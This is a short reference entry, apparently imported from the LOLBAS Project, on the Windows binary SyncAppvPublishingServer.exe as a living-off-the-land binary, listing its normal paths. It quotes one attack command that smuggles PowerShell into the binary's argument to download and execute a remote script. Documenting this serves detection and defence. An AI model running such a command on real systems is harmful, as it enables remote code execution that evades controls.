---
title: "SyncAppvPublishingServer.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# SyncAppvPublishingServer.exe

Used by App-v to get App-v server lists

## How attackers use it
- **Execute** (T1218): Example command on how inject Powershell code into the process
  `SyncAppvPublishingServer.exe "n;(New-Object Net.WebClient).DownloadString('{REMOTEURL:.ps1}') | IEX"`

## Normal locations
- `C:\Windows\System32\SyncAppvPublishingServer.exe`
- `C:\Windows\SysWOW64\SyncAppvPublishingServer.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
